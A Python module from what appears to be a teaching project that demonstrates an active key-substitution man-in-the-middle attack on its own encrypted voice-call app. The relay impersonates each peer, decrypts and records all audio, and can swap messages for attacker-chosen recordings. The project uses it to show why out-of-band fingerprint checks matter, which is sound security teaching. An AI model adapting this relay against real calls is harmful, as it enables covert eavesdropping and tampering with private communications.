"""Active key-substitution MITM relay (the "textbook" MITM attack).

Unlike TransparentRelay (which never touches the crypto), this relay runs
its *own* identity and does a full, independent handshake with each real
peer: towards A it claims to be B, towards B it claims to be A. Both real
peers end up sharing session keys with the relay, not with each other, so
the relay can decrypt every chunk, log/play the plaintext audio, and
re-encrypt it for the other side. This works unconditionally in insecure
mode, and in hardened mode it works UNLESS a human actually checks the
fingerprint shown in the GUI against the real peer's fingerprint out of
band (phone call, in person, a second channel) -- which is exactly the
point this project's write-up makes: no algorithm, by itself, can stop a
peer from simply handing out the wrong public key on first contact. Only
an out-of-band identity check can.
"""
import socket
import threading
import time

from securevoice.audio_io import save_wav
from securevoice.config import CAPTURE_DIR
from securevoice.net.voice_link import VoiceLink
import os


class ActiveKeySubRelay:
    def __init__(self, upstream_host: str, upstream_port: int, listen_port: int,
                 mode: str, pin: str = "4821", on_event=print, on_fingerprint=None):
        self.upstream_host = upstream_host
        self.upstream_port = upstream_port
        self.listen_port = listen_port
        self.mode = mode
        self.pin = pin
        self.on_event = on_event
        self.on_fingerprint = on_fingerprint   # usually: always return True (attacker doesn't care about warnings)

        self.link_to_a = VoiceLink("mitm", "sender", mode, pin, on_fingerprint=self.on_fingerprint, on_event=self._tag("A"))
        self.link_to_b = VoiceLink("mitm", "receiver", mode, pin, on_fingerprint=self.on_fingerprint, on_event=self._tag("B"))
        self._stop = threading.Event()
        self._capture_idx = 0
        self.connected = False
        self.intercepted_count = 0
        self.substitute_path: str | None = None   # set by the GUI: replace every forwarded message with this .wav
        self.substitute_once = False               # if True, substitute_path is consumed after ONE message then cleared
        self.last_pcm: bytes | None = None         # most recently decrypted plaintext, for the "listen live" button
        self.last_label: str | None = None         # which direction it came from ("A->B" / "B->A")
        self.last_ct: bytes | None = None          # raw ciphertext of that same message, for "before decrypt" playback

        # Browsable intercepted-message list ("ask #3"): every message this
        # relay has fully decrypted this run, always playable on demand --
        # the active relay has the real keys to both sides by design, so
        # (unlike the passive relay) there is never a "can't decrypt" case
        # here. The operator can listen to each ORIGINAL message at their
        # leisure before deciding what substitute_path/substitute_once
        # should do to the *next* message -- substitution can only ever act
        # going forward, never retroactively on a message already forwarded
        # (that is the real capability of a live MITM: you can't un-send a
        # packet already relayed).
        self.intercepted_items: list[dict] = []
        self._item_seq = 0
        # Bug fix: this relay used to only hook on_message_pcm, so a message
        # was fully decrypted+buffered THEN re-sent as one block at END --
        # fine for a short push-to-talk message, but for a live call (no
        # END until hangup) the other side heard total silence for the
        # whole call, then one huge burst at the end, and anything past
        # MAX_MESSAGE_SECONDS was silently dropped by the receiving
        # VoiceLink's overflow guard. Now each chunk is forwarded live as
        # it arrives (true real-time relay) UNLESS a .wav substitution is
        # armed for that message, in which case we fall back to the
        # original buffer-then-decide-then-send behavior (substitution is
        # inherently a "replace the whole message" feature and can't be
        # decided chunk-by-chunk before the message is complete). Tracked
        # per direction so a message/call started before the user ticked
        # the substitution checkbox is finished the way it started.
        self._live_forwarded = {"A->B": False, "B->A": False}
        # Bug fix (live audio sometimes never reached the other side after
        # pressing a substitution-choice button mid-demo): substitute_path
        # could change *between* two chunks of the SAME in-flight message
        # (the GUI buttons/checkbox write it from the Tk main thread while
        # chunks of an ongoing call are being relayed on a receiver thread),
        # so some of a message's chunks were live-forwarded and others were
        # silently skipped, and _forward() then saw _live_forwarded[label]
        # already True and returned without ever sending the substitute or
        # the missed chunks -- the result the receiver actually experienced
        # was dead air for part or all of that message. Now the substitute-
        # or-not decision is LATCHED once, from the first chunk of each
        # message, and reused for every later chunk/end of that same
        # message, guarded by a lock since the decision is read on the
        # relay's receiver thread but written from the GUI thread.
        self._sub_lock = threading.Lock()
        self._msg_in_progress = {"A->B": False, "B->A": False}
        self._msg_substituting = {"A->B": False, "B->A": False}

        # Raw ciphertext accumulation, mirrored alongside the plaintext pcm
        # buffering VoiceLink itself does -- so each finished intercepted
        # item carries BOTH its decrypted pcm (for the existing "after
        # decrypt" playback) and the matching raw ct bytes (for a new
        # "before decrypt" playback), letting the demo audibly contrast
        # "unreadable on the wire" against "fully recovered by this MITM".
        self._ct_buf = {"A->B": [], "B->A": []}

    def _collect_raw_chunk(self, ct_chunk: bytes, label: str) -> None:
        self._ct_buf[label].append(ct_chunk)

    def _tag(self, who):
        def _ev(level, msg):
            self.on_event(level, f"[mitm<->{who}] {msg}")
        return _ev

    def run(self) -> None:
        self.on_event("WARNING", "ACTIVE ATTACK: starting full key-substitution MITM "
                                  "(presenting our own identity to both real peers)")
        t_a = threading.Thread(target=self.link_to_a.listen_and_accept, args=("0.0.0.0", self.listen_port), daemon=True)
        t_a.start()
        # Keep the original 0.3s head start for link_to_a's listen socket
        # before this thread starts the (CPU-heavy, GIL-holding) RSA
        # handshake for link_to_b -- without it, chunk delivery to A was
        # observed to silently stall even though both handshakes still
        # complete (a pre-existing timing sensitivity, unrelated to the
        # retry loop below, which only kicks in for actual connect FAILURES
        # -- i.e. the receiver not listening at all yet).
        time.sleep(0.3)
        self._connect_to_receiver_with_retry()
        t_a.join()
        self.connected = True

        self.link_to_a.start_receiving(
            lambda pcm: self._forward(pcm, self.link_to_b, "A->B"),
            on_live_chunk=lambda chunk: self._forward_live_chunk(chunk, self.link_to_b, "A->B"),
            on_end=lambda total: self._forward_end(total, self.link_to_b, "A->B"),
            on_raw_chunk=lambda ct: self._collect_raw_chunk(ct, "A->B"),
        )
        self.link_to_b.start_receiving(
            lambda pcm: self._forward(pcm, self.link_to_a, "B->A"),
            on_live_chunk=lambda chunk: self._forward_live_chunk(chunk, self.link_to_a, "B->A"),
            on_end=lambda total: self._forward_end(total, self.link_to_a, "B->A"),
            on_raw_chunk=lambda ct: self._collect_raw_chunk(ct, "B->A"),
        )

    def _connect_to_receiver_with_retry(self, retry_seconds: float = 30.0, retry_interval: float = 1.0) -> None:
        """The real Receiver is very often started a few seconds AFTER the
        operator clicks 'Start relay' here (or started after the Sender) --
        unlike TransparentRelay (which waits for the Sender first and only
        then dials out to the receiver), this used to dial out to the
        receiver after a flat 0.3s and crash with ConnectionRefusedError the
        instant the receiver wasn't listening yet. The GUI then misreported
        that as "this port is already in use" (the generic OSError handler's
        guess for a DIFFERENT failure -- a bind conflict), which sent the
        operator looking in the wrong place. Retry instead, for as long as a
        human plausibly needs to go start the Receiver, and raise a precise
        error if it still never shows up."""
        deadline = time.time() + retry_seconds
        attempt = 0
        while True:
            if self._stop.is_set():
                raise ConnectionError("active relay was stopped before the receiver connection completed")
            attempt += 1
            try:
                self.link_to_b.connect_out(self.upstream_host, self.upstream_port)
                return
            except OSError as e:
                remaining = deadline - time.time()
                if remaining <= 0:
                    raise OSError(
                        f"could not reach the real receiver at {self.upstream_host}:{self.upstream_port} "
                        f"after {attempt} attempt(s) over {retry_seconds:.0f}s ({e}). Make sure the Receiver "
                        f"window is already connected/listening BEFORE starting this relay, that 'Real "
                        f"receiver IP' above is that machine's actual LAN IP (not 127.0.0.1 unless it really "
                        f"is the same machine), and that the Windows Firewall on the receiver's machine "
                        f"allows the incoming connection."
                    ) from e
                self.on_event("INFO", f"[mitm<->B] receiver not reachable yet ({e}) -- retrying "
                                       f"(attempt {attempt}, {remaining:.0f}s left; start the Receiver now "
                                       f"if you haven't already) ...")
                time.sleep(retry_interval)

    def _forward_live_chunk(self, pcm_chunk: bytes, outgoing_link: VoiceLink, label: str) -> None:
        """Called for EVERY chunk the instant it is decrypted -- this is
        what makes a live call through the active relay actually real-time.
        Skipped only while a .wav substitution is armed (see __init__), so
        that feature keeps working exactly as before."""
        if not self._msg_in_progress[label]:
            with self._sub_lock:
                self._msg_substituting[label] = bool(self.substitute_path)
            self._msg_in_progress[label] = True
        if self._msg_substituting[label]:
            return
        self._live_forwarded[label] = True
        try:
            outgoing_link.send_chunk(pcm_chunk)
        except OSError as e:
            self.on_event("WARNING", f"[{label}] live relay chunk failed: {e}")

    def _forward(self, pcm: bytes, outgoing_link: VoiceLink, label: str) -> None:
        """Fires on END for a message that fit under the MAX_MESSAGE_SECONDS
        buffering cap (see on_end/_forward_end for the past-the-cap case).
        Always saves+logs the full plaintext for the capture archive and
        the "listen live" button. Whether it also RE-SENDS that audio
        depends on whether this message was already relayed live chunk-by-
        chunk (see _forward_live_chunk): if so, _forward_end alone handles
        forwarding the END; if not (substitution was armed throughout),
        falls back to the original full-buffer substitute-then-send
        behavior."""
        self._capture_idx += 1
        self.intercepted_count += 1
        stamp = time.strftime("%Y%m%d_%H%M%S")
        path = os.path.join(CAPTURE_DIR, f"mitm_intercepted_{label.replace('>', '')}_{stamp}_{self._capture_idx}.wav")
        save_wav(path, pcm)
        self.on_event("WARNING", f"ACTIVE ATTACK: fully decrypted a {label} message "
                                  f"({len(pcm)} bytes of raw audio) -> saved to {path}")
        ct = b"".join(self._ct_buf[label])
        self._ct_buf[label] = []
        self.last_pcm = pcm
        self.last_label = label
        self.last_ct = ct
        self._item_seq += 1
        self.intercepted_items.append({"id": self._item_seq, "label": label, "t": time.time(), "pcm": pcm, "ct": ct})

        self._msg_in_progress[label] = False
        if self._live_forwarded[label]:
            # Already relayed live, chunk-by-chunk; on_end (always fires,
            # even past the MAX_MESSAGE_SECONDS buffering cap this
            # on_message_pcm callback is itself subject to) sends the END
            # and resets the flag -- nothing more to do here.
            return

        out_pcm = pcm
        if self._msg_substituting[label]:
            try:
                from securevoice.audio_io import load_wav_pcm
                out_pcm = load_wav_pcm(self.substitute_path)
                self.on_event("WARNING", f"ACTIVE ATTACK: substituted the {label} message with "
                                          f"{self.substitute_path} before forwarding it on")
            except OSError as e:
                self.on_event("WARNING", f"could not load substitute file {self.substitute_path}: {e}, "
                                          f"forwarding the real message instead")
            with self._sub_lock:
                if self.substitute_once:
                    self.substitute_path = None
                    self.substitute_once = False

        outgoing_link.send_message(out_pcm)

    def _forward_end(self, total_bytes, outgoing_link: VoiceLink, label: str) -> None:
        """Fires on EVERY END, even one that arrives after on_message_pcm's
        own MAX_MESSAGE_SECONDS buffering cap suppressed `_forward` for this
        message (a live call longer than that cap) -- without this, a long
        live call relayed live chunk-by-chunk would never get its END
        forwarded, leaving the outgoing side's message assembly hanging.
        Only acts when `_forward_live_chunk` actually sent at least one
        chunk for this message; otherwise `_forward` (if it ran) already
        sent the whole message+END itself via send_message."""
        self._ct_buf[label] = []
        if self._live_forwarded[label]:
            self._live_forwarded[label] = False
            self._msg_in_progress[label] = False
            try:
                outgoing_link.send_end(total_bytes=total_bytes if isinstance(total_bytes, int) else None)
            except OSError as e:
                self.on_event("WARNING", f"[{label}] live relay END failed: {e}")

    def play_last(self) -> bool:
        """Lets the attacker operator listen to the most recently intercepted
        plaintext audio on demand (the GUI's "Play Last Intercepted Message"
        button), instead of only knowing a .wav was saved to disk. Only
        meaningful on THIS relay (the full key-substitution MITM), because it
        is the only one that ever holds a session key -- TransparentRelay
        never decrypts anything, by design, so it has no content to play."""
        if not self.last_pcm:
            return False
        from securevoice.audio_io import play_pcm
        play_pcm(self.last_pcm)
        self.on_event("WARNING", f"ACTIVE ATTACK: operator played back the last intercepted "
                                  f"{self.last_label} message live through the MITM laptop's speakers")
        return True

    def list_items(self) -> list[dict]:
        """Metadata only (no pcm/ct payload bytes) for the GUI's intercepted-message Listbox."""
        return [{k: v for k, v in it.items() if k not in ("pcm", "ct")} for it in self.intercepted_items]

    def get_item_pcm(self, item_id: int) -> bytes | None:
        for it in self.intercepted_items:
            if it["id"] == item_id:
                return it["pcm"]
        return None

    def play_item(self, item_id: int) -> bool:
        pcm = self.get_item_pcm(item_id)
        if not pcm:
            return False
        from securevoice.audio_io import play_pcm
        play_pcm(pcm)
        self.on_event("WARNING", f"ACTIVE ATTACK: operator played back original intercepted item #{item_id}")
        return True

    def get_item_ct(self, item_id: int) -> bytes | None:
        for it in self.intercepted_items:
            if it["id"] == item_id:
                return it.get("ct")
        return None

    def play_item_before_decrypt(self, item_id: int) -> bool:
        """Plays the RAW ciphertext bytes of an intercepted item -- the
        'before decrypt' half of the demo, proving the wire traffic is
        unintelligible noise right up until this relay's own decrypt_chunk()
        call turns it into the real audio play_item() plays. Same item,
        both sides audible, operator's choice of which to hear."""
        ct = self.get_item_ct(item_id)
        if not ct:
            return False
        from securevoice.audio_io import play_raw_bytes_as_noise
        play_raw_bytes_as_noise(ct)
        self.on_event("WARNING", f"ACTIVE ATTACK: operator played back the RAW CIPHERTEXT of "
                                  f"intercepted item #{item_id} (before decrypt -- should sound like noise)")
        return True

    def play_last_before_decrypt(self) -> bool:
        if not self.last_ct:
            return False
        from securevoice.audio_io import play_raw_bytes_as_noise
        play_raw_bytes_as_noise(self.last_ct)
        self.on_event("WARNING", f"ACTIVE ATTACK: operator played back the RAW CIPHERTEXT of the last "
                                  f"intercepted {self.last_label} message (before decrypt -- should sound like noise)")
        return True

    def close(self) -> None:
        self._stop.set()
        self.link_to_a.close()
        self.link_to_b.close()
